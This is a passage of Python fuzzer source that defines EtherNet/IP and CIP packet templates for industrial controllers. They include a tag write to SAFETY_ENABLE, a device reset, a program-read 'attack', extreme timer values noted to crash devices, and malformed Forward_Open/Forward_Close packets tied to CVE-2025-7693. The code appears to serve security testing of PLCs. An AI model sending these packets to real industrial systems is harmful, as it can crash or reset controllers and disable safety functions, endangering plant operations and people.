                                ),
                            ),
                        ),
                        Block(
                            "CIP_Request",
                            children=(
                                Byte("Write_Tag_Service", 0x4D),
                                # ANSI symbol path: 0x91, len, name, pad to a word boundary
                                Byte("Tag_Path_Size", 0x08),
                                Byte("Tag_Path_Segment", 0x91),
                                Byte("Tag_Name_Length", 0x0D),
                                # Symbolic tag name is a device-side lookup key
                                # (ANSI extended symbol segment) - identifier injection
                                SmartString(
                                    "Tag_Name",
                                    "SAFETY_ENABLE",
                                    max_len=32,
                                    context=StringContext.CREDENTIAL,
                                ),
                                Byte("Tag_Name_Pad", 0x00, fuzzable=False),
                                Word("Data_Type", 0x00C1, endian="<"),
                                Word("Element_Count", 0x0001, endian="<"),
                                Byte("Tag_Value", 0x00),
                            ),
                        ),
                    ),
                ),
            ),
        )

        # Forward Open Request (Connection Manipulation)
        forward_open = Request(
            "EIP_Forward_Open",
            children=(
                Block(
                    "EIP_Encap_Header_FWD_OPEN",
                    children=(
                        Word("Command", 0x006F, endian="<"),
                        Size(
                            "Length",
                            block_name="Forward_Open_Data",
                            length=2,
                            endian="<",
                            inclusive=False,
                            fuzzable=False,
                        ),
                        DynamicDWord("Session_Handle", self._session_handle_value, endian="<"),
                        DWord("Status", 0x00000000, endian="<"),
                        QWord("Context", 0x0000000000000000, endian="<"),
                        DWord("Options", 0x00000000, endian="<"),
                    ),
                ),
                Block(
                    "Forward_Open_Data",
                    children=(
                        DWord("Interface_Handle", 0x00000000, endian="<"),
                        Word("Timeout", 0x0000, endian="<"),
                        Block(
                            "CPF_Header",
                            children=(
                                Word("Item_Count", 0x0002, endian="<"),
                                Word("Address_Type", 0x0000, endian="<"),
                                Word("Address_Length", 0x0000, endian="<"),
                                Word("Data_Type", 0x00B2, endian="<"),
                                Size(
                                    "Data_Length",
                                    block_name="CIP_Request",
                                    length=2,
                                    endian="<",
                                    inclusive=False,
                                ),
                            ),
                        ),
                        Block(
                            "CIP_Request",
                            children=(
                                Byte("Forward_Open_Service", 0x54),
                                Byte("Path_Size", 0x02),
                                Byte("Class_Segment", 0x20),
                                Byte("Class_ID", 0x06),
                                Byte("Instance_Segment", 0x24),
                                Byte("Instance_ID", 0x01),
                                Byte("Priority_Time_Tick", 0x01),
                                Byte("Timeout_Ticks", 0x05),
                                DWord("O_to_T_Connection_ID", 0x12345678, endian="<"),
                                DWord("T_to_O_Connection_ID", 0x87654321, endian="<"),
                                Word("Connection_Serial", 0x0100, endian="<"),
                                Word("Vendor_ID", 0x1234, endian="<"),
                                DWord("Originator_Serial", 0x56789ABC, endian="<"),
                                Byte("Connection_Timeout_Mult", 0x03),
                                Byte("Reserved1", 0x00),
                                Word("Reserved2", 0x0000, endian="<"),
                                # OT_RPI / TO_RPI: extreme values hit timer crashes.
                                # See ref/ethernetip/cve_patterns.json#enip-forward-open-rpi
                                Group(
                                    "O_to_T_RPI",
                                    values=[
                                        b"\x00\x00\x00\x00",  # 0
                                        b"\x01\x00\x00\x00",  # 1
                                        b"\xe8\x03\x00\x00",  # 1000
                                        b"\x40\x42\x0f\x00",  # 1000000
                                        b"\xff\xff\xff\xff",  # 0xFFFFFFFF
                                    ],
                                ),
                                Word("O_to_T_Network_Params", 0x43F4, endian="<"),
                                Group(
                                    "T_to_O_RPI",
                                    values=[
                                        b"\x00\x00\x00\x00",  # 0
                                        b"\x01\x00\x00\x00",  # 1
                                        b"\xe8\x03\x00\x00",  # 1000
                                        b"\x40\x42\x0f\x00",  # 1000000
                                        b"\xff\xff\xff\xff",  # 0xFFFFFFFF
                                    ],
                                ),
                                Word("T_to_O_Network_Params", 0x43F4, endian="<"),
                                Byte("Transport_Type_Trigger", 0xA3),
                                Byte("Connection_Path_Size", 0x01),
                                Byte("Port_Segment", 0x01),
                                Byte("Link_Address", 0x00),
                            ),
                        ),
                    ),
                ),
            ),
        )

        # CIP Reset Service (can cause device restart)
        reset_service = Request(
            "EIP_CIP_Reset",
            children=(
                Block(
                    "EIP_Encap_Header_RESET",
                    children=(
                        Word("Command", 0x006F, endian="<"),
                        Size(
                            "Length",
                            block_name="CIP_Reset_Data",
                            length=2,
                            endian="<",
                            inclusive=False,
                            fuzzable=False,
                        ),
                        DynamicDWord("Session_Handle", self._session_handle_value, endian="<"),
                        DWord("Status", 0x00000000, endian="<"),
                        QWord("Context", 0x0000000000000000, endian="<"),
                        DWord("Options", 0x00000000, endian="<"),
                    ),
                ),
                Block(
                    "CIP_Reset_Data",
                    children=(
                        DWord("Interface_Handle", 0x00000000, endian="<"),
                        Word("Timeout", 0x0000, endian="<"),
                        Block(
                            "CPF_Header",
                            children=(
                                Word("Item_Count", 0x0002, endian="<"),
                                Word("Address_Type", 0x0000, endian="<"),
                                Word("Address_Length", 0x0000, endian="<"),
                                Word("Data_Type", 0x00B2, endian="<"),
                                Word("Data_Length", 0x0006, endian="<"),
                            ),
                        ),
                        Block(
                            "CIP_Request",
                            children=(
                                Byte("Service", 0x05),  # Reset
                                Byte("Path_Size", 0x02),
                                Byte("Class_Segment", 0x20),
                                Byte("Class_ID", 0x01),
                                Byte("Instance_Segment", 0x24),
                                Byte("Instance_ID", 0x01),
                            ),
                        ),
                    ),
                ),
            ),
        )

        # Program Upload/Download Attack
        program_attack = Request(
            "EIP_Program_Attack",
            children=(
                Block(
                    "EIP_Encap_Header_PROG",
                    children=(
                        Word("Command", 0x006F, endian="<"),
                        Size(
                            "Length",
                            block_name="CIP_Program_Data",
                            length=2,
                            endian="<",
                            inclusive=False,
                            fuzzable=False,
                        ),
                        DynamicDWord("Session_Handle", self._session_handle_value, endian="<"),
                        DWord("Status", 0x00000000, endian="<"),
                        QWord("Context", 0x0000000000000000, endian="<"),
                        DWord("Options", 0x00000000, endian="<"),
                    ),
                ),
                Block(
                    "CIP_Program_Data",
                    children=(
                        DWord("Interface_Handle", 0x00000000, endian="<"),
                        Word("Timeout", 0x0000, endian="<"),
                        Block(
                            "CPF_Header",
                            children=(
                                Word("Item_Count", 0x0002, endian="<"),
                                Word("Address_Type", 0x0000, endian="<"),
                                Word("Address_Length", 0x0000, endian="<"),
                                Word("Data_Type", 0x00B2, endian="<"),
                                Size(
                                    "Data_Length",
                                    block_name="CIP_Request",
                                    length=2,
                                    endian="<",
                                    inclusive=False,
                                ),
                            ),
                        ),
                        Block(
                            "CIP_Request",
                            children=(
                                Byte("Service", 0x50),  # Read template service
                                Byte("Path_Size", 0x03),
                                Byte("Class_Segment", 0x20),
                                Byte("Class_ID", 0x68),  # Symbol Object
                                Byte("Instance_Segment", 0x25),  # Extended
                                Word("Instance_ID", 0x0000, endian="<"),
                                Word("Offset", 0x0000, endian="<"),
                                Word("Element_Count", 0x0064, endian="<"),
                            ),
                        ),
                    ),
                ),
            ),
        )

        # ================================================================
        # PHASE 4: BOUNDARY ATTACKS (~3 minutes)
        # Field boundary testing for edge cases
        # ================================================================

        # CPF Item Count boundary testing
        cpf_boundary = Request(
            "EIP_CPF_Boundary",
            children=(
                Block(
                    "EIP_Encap_Header_CPF",
                    children=(
                        Word("Command", 0x006F, endian="<"),
                        Size(
                            "Length",
                            block_name="CIP_CPF_Data",
                            length=2,
                            endian="<",
                            inclusive=False,
                            fuzzable=False,
                        ),
                        DynamicDWord(
                            "Session_Handle", self._session_handle_value, endian="<", fuzzable=False
                        ),
                        DWord("Status", 0x00000000, endian="<", fuzzable=False),
                        QWord("Context", 0x0000000000000000, endian="<", fuzzable=False),
                        DWord("Options", 0x00000000, endian="<", fuzzable=False),
                    ),
                ),
                Block(
                    "CIP_CPF_Data",
                    children=(
                        DWord("Interface_Handle", 0x00000000, endian="<", fuzzable=False),
                        Word("Timeout", 0x0000, endian="<", fuzzable=False),
                        Group(
                            "Item_Count_Boundary",
                            values=[
                                b"\x00\x00",  # Zero items (invalid)
                                b"\x00\x01",  # One item
                                b"\x00\x02",  # Two items (typical)
                                b"\x00\x03",  # Three items
                                b"\x00\xff",  # 255 items
                                b"\xff\xff",  # Maximum
                            ],
                        ),
                        Word("Address_Type", 0x0000, endian="<", fuzzable=False),
                        Word("Address_Length", 0x0000, endian="<", fuzzable=False),
                        Word("Data_Type", 0x00B2, endian="<", fuzzable=False),
                        Word("Data_Length", 0x0006, endian="<", fuzzable=False),
                        Block(
                            "CIP_Request",
                            children=(
                                Byte("Service", 0x0E, fuzzable=False),
                                Byte("Path_Size", 0x02, fuzzable=False),
                                Byte("Class_Segment", 0x20, fuzzable=False),
                                # Class/instance VALUE bytes are default-fuzzable
                                # per ref/ethernetip/cve_patterns.json#enip-cip-path-encoding
                                Byte("Class_ID", 0x01),
                                Byte("Instance_Segment", 0x24, fuzzable=False),
                                Byte("Instance_ID", 0x01),
                            ),
                        ),
                    ),
                ),
            ),
        )

        # Context field boundary testing
        context_boundary = Request(
            "EIP_Context_Boundary",
            children=(
                Block(
                    "EIP_Header_Ctx",
                    children=(
                        Word("Command", 0x006F, endian="<", fuzzable=False),
                        Size(
                            "Length",
                            block_name="CIP_Ctx_Data",
                            length=2,
                            endian="<",
                            inclusive=False,
                            fuzzable=False,
                        ),
                        DynamicDWord(
                            "Session_Handle", self._session_handle_value, endian="<", fuzzable=False
                        ),
                        DWord("Status", 0x00000000, endian="<", fuzzable=False),
                        Group(
                            "Context_Boundary",
                            values=[
                                b"\x00\x00\x00\x00\x00\x00\x00\x00",  # Zero
                                b"\x00\x00\x00\x00\x00\x00\x00\x01",  # Minimum
                                b"\x7f\xff\xff\xff\xff\xff\xff\xff",  # Max positive
                                b"\x80\x00\x00\x00\x00\x00\x00\x00",  # Sign bit
                                b"\xff\xff\xff\xff\xff\xff\xff\xff",  # Maximum
                                b"\xde\xad\xbe\xef\xca\xfe\xba\xbe",  # Test pattern
                            ],
                        ),
                        DWord("Options", 0x00000000, endian="<", fuzzable=False),
                    ),
                ),
                Block(
                    "CIP_Ctx_Data",
                    children=(
                        DWord("Interface_Handle", 0x00000000, endian="<", fuzzable=False),
                        Word("Timeout", 0x0000, endian="<", fuzzable=False),
                        Block(
                            "CPF_Header",
                            children=(
                                Word("Item_Count", 0x0002, endian="<", fuzzable=False),
                                Word("Address_Type", 0x0000, endian="<", fuzzable=False),
                                Word("Address_Length", 0x0000, endian="<", fuzzable=False),
                                Word("Data_Type", 0x00B2, endian="<", fuzzable=False),
                                Word("Data_Length", 0x0008, endian="<", fuzzable=False),
                            ),
                        ),
                        Block(
                            "CIP_Request",
                            children=(
                                Byte("Service", 0x0E, fuzzable=False),
                                Byte("Path_Size", 0x03, fuzzable=False),
                                Byte("Class_Segment", 0x20, fuzzable=False),
                                # Class/instance/attribute VALUE bytes are default-fuzzable
                                # per ref/ethernetip/cve_patterns.json#enip-cip-path-encoding
                                Byte("Class_ID", 0x01),
                                Byte("Instance_Segment", 0x24, fuzzable=False),
                                Byte("Instance_ID", 0x01),
                                # Attribute_ID is an EPATH segment (0x30 <id>), not request data
                                Byte("Attribute_Segment", 0x30, fuzzable=False),
                                Byte("Attribute_ID", 0x01),
                            ),
                        ),
                    ),
                ),
            ),
        )

        # ================================================================
        # PHASE 5: REMAINING TESTS
        # Read operations, session management, network objects
        # ================================================================

        # List Services Request (Device Enumeration)
        list_services = Request(
            "EIP_List_Services",
            children=(
                Block(
                    "EIP_Encap_Header_LIST_SERVICES",
                    children=(
                        Word("Command", 0x0004, endian="<"),
                        Word("Length", 0x0000, endian="<"),
                        DWord("Session_Handle", 0x00000000, endian="<"),
                        DWord("Status", 0x00000000, endian="<"),
                        QWord("Context", 0x0000000000000000, endian="<"),
                        DWord("Options", 0x00000000, endian="<"),
                    ),
                ),
            ),
        )

        # List Identity Request (Device Information Disclosure)
        list_identity = Request(
            "EIP_List_Identity",
            children=(
                Block(
                    "EIP_Encap_Header_LIST_IDENTITY",
                    children=(
                        Word("Command", 0x0063, endian="<"),
                        Word("Length", 0x0000, endian="<"),
                        DWord("Session_Handle", 0x00000000, endian="<"),
                        DWord("Status", 0x00000000, endian="<"),
                        QWord("Context", 0x0000000000000000, endian="<"),
                        DWord("Options", 0x00000000, endian="<"),
                    ),
                ),
            ),
        )

        # Register Session (Session Establishment)
        register_session = Request(
            "EIP_Register_Session",
            children=(
                Block(
                    "EIP_Encap_Header_REGISTER",
                    children=(
                        Word("Command", 0x0065, endian="<"),
                        Size(
                            "Length",
                            block_name="Register_Data",
                            length=2,
                            endian="<",
                            inclusive=False,
                            fuzzable=False,
                        ),
                        DWord("Session_Handle", 0x00000000, endian="<"),
                        DWord("Status", 0x00000000, endian="<"),
                        QWord("Context", 0x0000000000000000, endian="<"),
                        DWord("Options", 0x00000000, endian="<"),
                    ),
                ),
                Block(
                    "Register_Data",
                    children=(
                        Word("Protocol_Version", 0x0001, endian="<"),
                        Word("Options_Flags", 0x0000, endian="<"),
                    ),
                ),
            ),
        )

        # Unregister Session
        unregister_session = Request(
            "EIP_Unregister_Session",
            children=(
                Block(
                    "EIP_Encap_Header_UNREG",
                    children=(
                        Word("Command", 0x0066, endian="<"),
                        Word("Length", 0x0000, endian="<"),
                        DynamicDWord("Session_Handle", self._session_handle_value, endian="<"),
                        DWord("Status", 0x00000000, endian="<"),
                        QWord("Context", 0x0000000000000000, endian="<"),
                        DWord("Options", 0x00000000, endian="<"),
                    ),
                ),
            ),
        )

        # NOP (Keep-alive)
        nop = Request(
            "EIP_NOP",
            children=(
                Block(
                    "EIP_Encap_Header_NOP",
                    children=(
                        Word("Command", 0x0000, endian="<"),
                        Word("Length", 0x0000, endian="<"),
                        DWord("Session_Handle", 0x00000000, endian="<"),
                        DWord("Status", 0x00000000, endian="<"),
                        QWord("Context", 0x0000000000000000, endian="<"),
                        DWord("Options", 0x00000000, endian="<"),
                    ),
                ),
            ),
        )

        # CIP Get Attribute Single (Data Extraction)
        get_attribute = Request(
            "EIP_CIP_Get_Attribute",
            children=(
                Block(
                    "EIP_Encap_Header_GET_ATTR",
                    children=(
                        Word("Command", 0x006F, endian="<"),
                        Size(
                            "Length",
                            block_name="CIP_Get_Attribute_Data",
                            length=2,
                            endian="<",
                            inclusive=False,
                            fuzzable=False,
                        ),
                        DynamicDWord("Session_Handle", self._session_handle_value, endian="<"),
                        DWord("Status", 0x00000000, endian="<"),
                        QWord("Context", 0x0000000000000000, endian="<"),
                        DWord("Options", 0x00000000, endian="<"),
                    ),
                ),
                Block(
                    "CIP_Get_Attribute_Data",
                    children=(
                        DWord("Interface_Handle", 0x00000000, endian="<"),
                        Word("Timeout", 0x0000, endian="<"),
                        Block(
                            "CPF_Header",
                            children=(
                                Word("Item_Count", 0x0002, endian="<"),
                                Word("Address_Type", 0x0000, endian="<"),
                                Word("Address_Length", 0x0000, endian="<"),
                                Word("Data_Type", 0x00B2, endian="<"),
                                Word("Data_Length", 0x0008, endian="<"),
                            ),
                        ),
                        Block(
                            "CIP_Request",
                            children=(
                                Byte("Service", 0x0E, fuzzable=svc_fuzzable),
                                Byte("Request_Path_Size", 0x03),
                                Byte("Class_Segment", 0x20),
                                Byte("Class_ID", 0x01),
                                Byte("Instance_Segment", 0x24),
                                Byte("Instance_ID", 0x01),
                                # Attribute_ID is an EPATH segment (0x30 <id>), not request data
                                Byte("Attribute_Segment", 0x30, fuzzable=False),
                                Byte("Attribute_ID", 0x01),
                            ),
                        ),
                    ),
                ),
            ),
        )

        # CIP Get Attribute All (Full object dump)
        get_all = Request(
            "EIP_CIP_Get_Attribute_All",
            children=(
                Block(
                    "EIP_Encap_Header_GET_ALL",
                    children=(
                        Word("Command", 0x006F, endian="<"),
                        Size(
                            "Length",
                            block_name="CIP_Get_All_Data",
                            length=2,
                            endian="<",
                            inclusive=False,
                            fuzzable=False,
                        ),
                        DynamicDWord("Session_Handle", self._session_handle_value, endian="<"),
                        DWord("Status", 0x00000000, endian="<"),
                        QWord("Context", 0x0000000000000000, endian="<"),
                        DWord("Options", 0x00000000, endian="<"),
                    ),
                ),
                Block(
                    "CIP_Get_All_Data",
                    children=(
                        DWord("Interface_Handle", 0x00000000, endian="<"),
                        Word("Timeout", 0x0000, endian="<"),
                        Block(
                            "CPF_Header",
                            children=(
                                Word("Item_Count", 0x0002, endian="<"),
                                Word("Address_Type", 0x0000, endian="<"),
                                Word("Address_Length", 0x0000, endian="<"),
                                Word("Data_Type", 0x00B2, endian="<"),
                                Word("Data_Length", 0x0006, endian="<"),
                            ),
                        ),
                        Block(
                            "CIP_Request",
                            children=(
                                Byte("Service", 0x01, fuzzable=svc_fuzzable),  # Get Attributes All
                                Byte("Path_Size", 0x02),
                                Byte("Class_Segment", 0x20),
                                Byte("Class_ID", 0x01),  # Identity
                                Byte("Instance_Segment", 0x24),
                                Byte("Instance_ID", 0x01),
                            ),
                        ),
                    ),
                ),
            ),
        )

        # CIP Read Tag Service (Tag Data Extraction)
        read_tag = Request(
            "EIP_CIP_Read_Tag",
            children=(
                Block(
                    "EIP_Encap_Header_READ_TAG",
                    children=(
                        Word("Command", 0x006F, endian="<"),
                        Size(
                            "Length",
                            block_name="CIP_Read_Tag_Data",
                            length=2,
                            endian="<",
                            inclusive=False,
                            fuzzable=False,
                        ),
                        DynamicDWord("Session_Handle", self._session_handle_value, endian="<"),
                        DWord("Status", 0x00000000, endian="<"),
                        QWord("Context", 0x0000000000000000, endian="<"),
                        DWord("Options", 0x00000000, endian="<"),
                    ),
                ),
                Block(
                    "CIP_Read_Tag_Data",
                    children=(
                        DWord("Interface_Handle", 0x00000000, endian="<"),
                        Word("Timeout", 0x0000, endian="<"),
                        Block(
                            "CPF_Header",
                            children=(
                                Word("Item_Count", 0x0002, endian="<"),
                                Word("Address_Type", 0x0000, endian="<"),
                                Word("Address_Length", 0x0000, endian="<"),
                                Word("Data_Type", 0x00B2, endian="<"),
                                Size(
                                    "Data_Length",
                                    block_name="CIP_Request",
                                    length=2,
                                    endian="<",
                                    inclusive=False,
                                ),
                            ),
                        ),
                        Block(
                            "CIP_Request",
                            children=(
                                Byte("Read_Tag_Service", 0x4C, fuzzable=svc_fuzzable),
                                # Path size counts 16-bit words of the whole symbolic
                                # segment (0x91, len, name, pad), rounded up.
                                Size(
                                    "Tag_Path_Size",
                                    block_name="Tag_Path",
                                    length=1,
                                    math=lambda n: (n + 1) // 2,
                                ),
                                Block(
                                    "Tag_Path",
                                    children=(
                                        Byte("Tag_Path_Segment", 0x91),
                                        Size(
                                            "Tag_Name_Length",
                                            block_name="Tag_Name",
                                            length=1,
                                            inclusive=False,
                                        ),
                                        # Symbolic tag name is a device-side lookup key
                                        # (ANSI extended symbol segment) - identifier injection
                                        SmartString(
                                            "Tag_Name",
                                            "PASSWORD",
                                            max_len=32,
                                            context=StringContext.CREDENTIAL,
                                        ),
                                    ),
                                ),
                                # Pad byte only when the segment is an odd number of bytes
                                _WordPad("Tag_Path_Pad", block_name="Tag_Path"),
                                Word("Element_Count", 0x0001, endian="<"),
                            ),
                        ),
                    ),
                ),
            ),
        )

        # CIP Multiple Service Packet
        multiple_service = Request(
            "EIP_CIP_Multiple_Service",
            children=(
                Block(
                    "EIP_Encap_Header_MULTI",
                    children=(
                        Word("Command", 0x006F, endian="<"),
                        Size(
                            "Length",
                            block_name="CIP_Multi_Data",
                            length=2,
                            endian="<",
                            inclusive=False,
                            fuzzable=False,
                        ),
                        DynamicDWord("Session_Handle", self._session_handle_value, endian="<"),
                        DWord("Status", 0x00000000, endian="<"),
                        QWord("Context", 0x0000000000000000, endian="<"),
                        DWord("Options", 0x00000000, endian="<"),
                    ),
                ),
                Block(
                    "CIP_Multi_Data",
                    children=(
                        DWord("Interface_Handle", 0x00000000, endian="<"),
                        Word("Timeout", 0x0000, endian="<"),
                        Block(
                            "CPF_Header",
                            children=(
                                Word("Item_Count", 0x0002, endian="<"),
                                Word("Address_Type", 0x0000, endian="<"),
                                Word("Address_Length", 0x0000, endian="<"),
                                Word("Data_Type", 0x00B2, endian="<"),
                                Word("Data_Length", 0x0018, endian="<"),
                            ),
                        ),
                        Block(
                            "CIP_Request",
                            children=(
                                Byte(
                                    "Service", 0x0A, fuzzable=svc_fuzzable
                                ),  # Multiple Service Packet
                                Byte("Path_Size", 0x02),
                                Byte("Class_Segment", 0x20),
                                Byte("Class_ID", 0x02),  # Message Router
                                Byte("Instance_Segment", 0x24),
                                Byte("Instance_ID", 0x01),
                                Word("Service_Count", 0x0002, endian="<"),
                                Word("Offset1", 0x0006, endian="<"),
                                Word("Offset2", 0x000C, endian="<"),
                                # First service request (Get Attribute Single)
                                Byte("Svc1_Service", 0x0E, fuzzable=svc_fuzzable),
                                Byte("Svc1_Path_Size", 0x02),
                                Byte("Svc1_Class_Seg", 0x20),
                                Byte("Svc1_Class", 0x01),
                                Byte("Svc1_Inst_Seg", 0x24),
                                Byte("Svc1_Inst", 0x01),
                                # Second service request
                                Byte("Svc2_Service", 0x01, fuzzable=svc_fuzzable),
                                Byte("Svc2_Path_Size", 0x02),
                                Byte("Svc2_Class_Seg", 0x20),
                                Byte("Svc2_Class", 0x01),
                                Byte("Svc2_Inst_Seg", 0x24),
                                Byte("Svc2_Inst", 0x01),
                            ),
                        ),
                    ),
                ),
            ),
        )

        # Forward Close Request
        forward_close = Request(
            "EIP_Forward_Close",
            children=(
                Block(
                    "EIP_Encap_Header_FWD_CLOSE",
                    children=(
                        Word("Command", 0x006F, endian="<"),
                        Size(
                            "Length",
                            block_name="Forward_Close_Data",
                            length=2,
                            endian="<",
                            inclusive=False,
                            fuzzable=False,
                        ),
                        DynamicDWord("Session_Handle", self._session_handle_value, endian="<"),
                        DWord("Status", 0x00000000, endian="<"),
                        QWord("Context", 0x0000000000000000, endian="<"),
                        DWord("Options", 0x00000000, endian="<"),
                    ),
                ),
                Block(
                    "Forward_Close_Data",
                    children=(
                        DWord("Interface_Handle", 0x00000000, endian="<"),
                        Word("Timeout", 0x0000, endian="<"),
                        Block(
                            "CPF_Header",
                            children=(
                                Word("Item_Count", 0x0002, endian="<"),
                                Word("Address_Type", 0x0000, endian="<"),
                                Word("Address_Length", 0x0000, endian="<"),
                                Word("Data_Type", 0x00B2, endian="<"),
                                Word("Data_Length", 0x0012, endian="<"),
                            ),
                        ),
                        Block(
                            "CIP_Request",
                            children=(
                                Byte("Forward_Close_Service", 0x4E, fuzzable=svc_fuzzable),
                                Byte("Path_Size", 0x02),
                                Byte("Class_Segment", 0x20),
                                Byte("Class_ID", 0x06),  # Connection Manager
                                Byte("Instance_Segment", 0x24),
                                Byte("Instance_ID", 0x01),
                                Byte("Priority_Time_Tick", 0x01),
                                Byte("Timeout_Ticks", 0x05),
                                Word("Connection_Serial", 0x0100, endian="<"),
                                Word("Vendor_ID", 0x1234, endian="<"),
                                DWord("Originator_Serial", 0x56789ABC, endian="<"),
                                Byte("Connection_Path_Size", 0x00),
                                Byte("Reserved", 0x00),
                            ),
                        ),
                    ),
                ),
            ),
        )

        # ================================================================
        # PHASE 2b: CIP CONNECTION-MANAGEMENT MALFORMATION
        # Dedicated malformed Forward_Close / Forward_Open and an oversized
        # Connection Manager EPATH. Confirmed fault: CVE-2025-7693 (malformed
        # CIP Forward_Close faults Rockwell Micro850).
        # ================================================================

        # Forward_Close with a connection-path-size byte that disagrees with the
        # EPATH bytes actually present (declared 0x00 / 0xFF / mismatched vs the
        # real 2-word path). A device that trusts the size field over-reads or
        # under-reads the connection path. Confirmed fault: CVE-2025-7693.
        forward_close_malformed = Request(
            "EIP_ForwardClose_Malformed",
            children=(
                Block(
                    "EIP_Encap_Header_FWD_CLOSE_MAL",
                    children=(
                        Word("Command", 0x006F, endian="<", fuzzable=False),
                        Size(
                            "Length",
                            block_name="Forward_Close_Mal_Data",
                            length=2,
                            endian="<",
                            inclusive=False,
                            fuzzable=False,
                        ),
                        DynamicDWord(
                            "Session_Handle", self._session_handle_value, endian="<", fuzzable=False
                        ),
                        DWord("Status", 0x00000000, endian="<", fuzzable=False),
                        QWord("Context", 0x0000000000000000, endian="<", fuzzable=False),
                        DWord("Options", 0x00000000, endian="<", fuzzable=False),
                    ),
                ),
                Block(
                    "Forward_Close_Mal_Data",
                    children=(
                        DWord("Interface_Handle", 0x00000000, endian="<", fuzzable=False),
                        Word("Timeout", 0x0000, endian="<", fuzzable=False),
                        Block(
                            "CPF_Header",
                            children=(
                                Word("Item_Count", 0x0002, endian="<", fuzzable=False),
                                Word("Address_Type", 0x0000, endian="<", fuzzable=False),
                                Word("Address_Length", 0x0000, endian="<", fuzzable=False),
                                Word("Data_Type", 0x00B2, endian="<", fuzzable=False),
                                Size(
                                    "Data_Length",
                                    block_name="CIP_Request_FwdCloseMal",
                                    length=2,
                                    endian="<",
                                    inclusive=False,
                                    fuzzable=False,
                                ),
                            ),
                        ),
                        Block(
                            "CIP_Request_FwdCloseMal",
                            children=(
                                Byte("Forward_Close_Service", 0x4E, fuzzable=False),
                                Byte("Request_Path_Size", 0x02, fuzzable=False),
                                Byte("Class_Segment", 0x20, fuzzable=False),
                                Byte("Class_ID", 0x06, fuzzable=False),  # Connection Manager
                                Byte("Instance_Segment", 0x24, fuzzable=False),
                                Byte("Instance_ID", 0x01, fuzzable=False),
                                Byte("Priority_Time_Tick", 0x01, fuzzable=False),
                                Byte("Timeout_Ticks", 0x05, fuzzable=False),
                                Word("Connection_Serial", 0x0100, endian="<", fuzzable=False),
                                Word("Vendor_ID", 0x1234, endian="<", fuzzable=False),
                                DWord("Originator_Serial", 0x56789ABC, endian="<", fuzzable=False),
                                # Malformed connection-path-size: disagrees with the
                                # EPATH bytes actually present below (CVE-2025-7693).
                                # The 2-word EPATH never matches any declared size.
                                Group(
                                    "Connection_Path_Size",
                                    values=[
                                        b"\x00",  # claims no path, but EPATH present
                                        b"\xff",  # claims 255 words, far more than present
                                        b"\x08",  # mismatched: claims 8 words, 2 present
                                    ],
                                ),
                                Byte("Reserved", 0x00, fuzzable=False),
                                # EPATH bytes present regardless of the size byte
                                Byte("Conn_Path_Class_Seg", 0x20, fuzzable=False),
                                Byte("Conn_Path_Class", 0x02, fuzzable=False),
                                Byte("Conn_Path_Inst_Seg", 0x24, fuzzable=False),
                                Byte("Conn_Path_Inst", 0x01, fuzzable=False),
                            ),
                        ),
                    ),
                ),
            ),
        )

        # Forward_Open with a connection-path-size larger than the EPATH present
        # and oversized/mismatched network-connection-params. The single-word
        # path present is dwarfed by the declared 0xFF/0x40/0x7F size, and the
        # network params request an out-of-range connection size.
        forward_open_malformed = Request(
            "EIP_ForwardOpen_Malformed",
            children=(
                Block(
                    "EIP_Encap_Header_FWD_OPEN_MAL",
                    children=(
                        Word("Command", 0x006F, endian="<", fuzzable=False),
                        Size(
                            "Length",
                            block_name="Forward_Open_Mal_Data",
                            length=2,
                            endian="<",
                            inclusive=False,
                            fuzzable=False,
                        ),
                        DynamicDWord(
                            "Session_Handle", self._session_handle_value, endian="<", fuzzable=False
                        ),
                        DWord("Status", 0x00000000, endian="<", fuzzable=False),
                        QWord("Context", 0x0000000000000000, endian="<", fuzzable=False),
                        DWord("Options", 0x00000000, endian="<", fuzzable=False),
                    ),
                ),
                Block(
                    "Forward_Open_Mal_Data",
                    children=(
                        DWord("Interface_Handle", 0x00000000, endian="<", fuzzable=False),
                        Word("Timeout", 0x0000, endian="<", fuzzable=False),
                        Block(
                            "CPF_Header",
                            children=(
                                Word("Item_Count", 0x0002, endian="<", fuzzable=False),
                                Word("Address_Type", 0x0000, endian="<", fuzzable=False),
                                Word("Address_Length", 0x0000, endian="<", fuzzable=False),
                                Word("Data_Type", 0x00B2, endian="<", fuzzable=False),
                                Size(
                                    "Data_Length",
                                    block_name="CIP_Request_FwdOpenMal",
                                    length=2,
                                    endian="<",
                                    inclusive=False,
                                    fuzzable=False,
                                ),
                            ),
                        ),
                        Block(
                            "CIP_Request_FwdOpenMal",
                            children=(
                                Byte("Forward_Open_Service", 0x54, fuzzable=False),
                                Byte("Request_Path_Size", 0x02, fuzzable=False),
                                Byte("Class_Segment", 0x20, fuzzable=False),
                                Byte("Class_ID", 0x06, fuzzable=False),  # Connection Manager
                                Byte("Instance_Segment", 0x24, fuzzable=False),
                                Byte("Instance_ID", 0x01, fuzzable=False),
                                Byte("Priority_Time_Tick", 0x01, fuzzable=False),
                                Byte("Timeout_Ticks", 0x05, fuzzable=False),
                                DWord(
                                    "O_to_T_Connection_ID", 0x12345678, endian="<", fuzzable=False
                                ),
                                DWord(
                                    "T_to_O_Connection_ID", 0x87654321, endian="<", fuzzable=False
                                ),
                                Word("Connection_Serial", 0x0100, endian="<", fuzzable=False),
                                Word("Vendor_ID", 0x1234, endian="<", fuzzable=False),
                                DWord("Originator_Serial", 0x56789ABC, endian="<", fuzzable=False),
                                Byte("Connection_Timeout_Mult", 0x03, fuzzable=False),
                                Byte("Reserved1", 0x00, fuzzable=False),
                                Word("Reserved2", 0x0000, endian="<", fuzzable=False),
                                DWord("O_to_T_RPI", 0x000186A0, endian="<", fuzzable=False),
                                # Oversized / mismatched network-connection-params:
                                # the low bits encode connection size, so 0xFFFF
                                # requests an out-of-range O->T connection buffer.
                                Group(
                                    "O_to_T_Network_Params",
                                    values=[
                                        b"\xff\xff",  # maximum
                                        b"\xff\x7f",  # large, redundant-owner set
                                        b"\x00\x08",  # size 0 but large-type bit
                                    ],
                                ),
                                DWord("T_to_O_RPI", 0x000186A0, endian="<", fuzzable=False),
                                Group(
                                    "T_to_O_Network_Params",
                                    values=[
                                        b"\xff\xff",
                                        b"\xff\x7f",
                                        b"\x00\x08",
                                    ],
                                ),
                                Byte("Transport_Type_Trigger", 0xA3, fuzzable=False),
                                # connection-path-size larger than the 1 word present
                                Group(
                                    "Connection_Path_Size",
                                    values=[
                                        b"\xff",  # 255 words declared, 1 present
                                        b"\x40",  # 64 words declared
                                        b"\x7f",  # 127 words declared
                                    ],
                                ),
                                Byte("Port_Segment", 0x01, fuzzable=False),
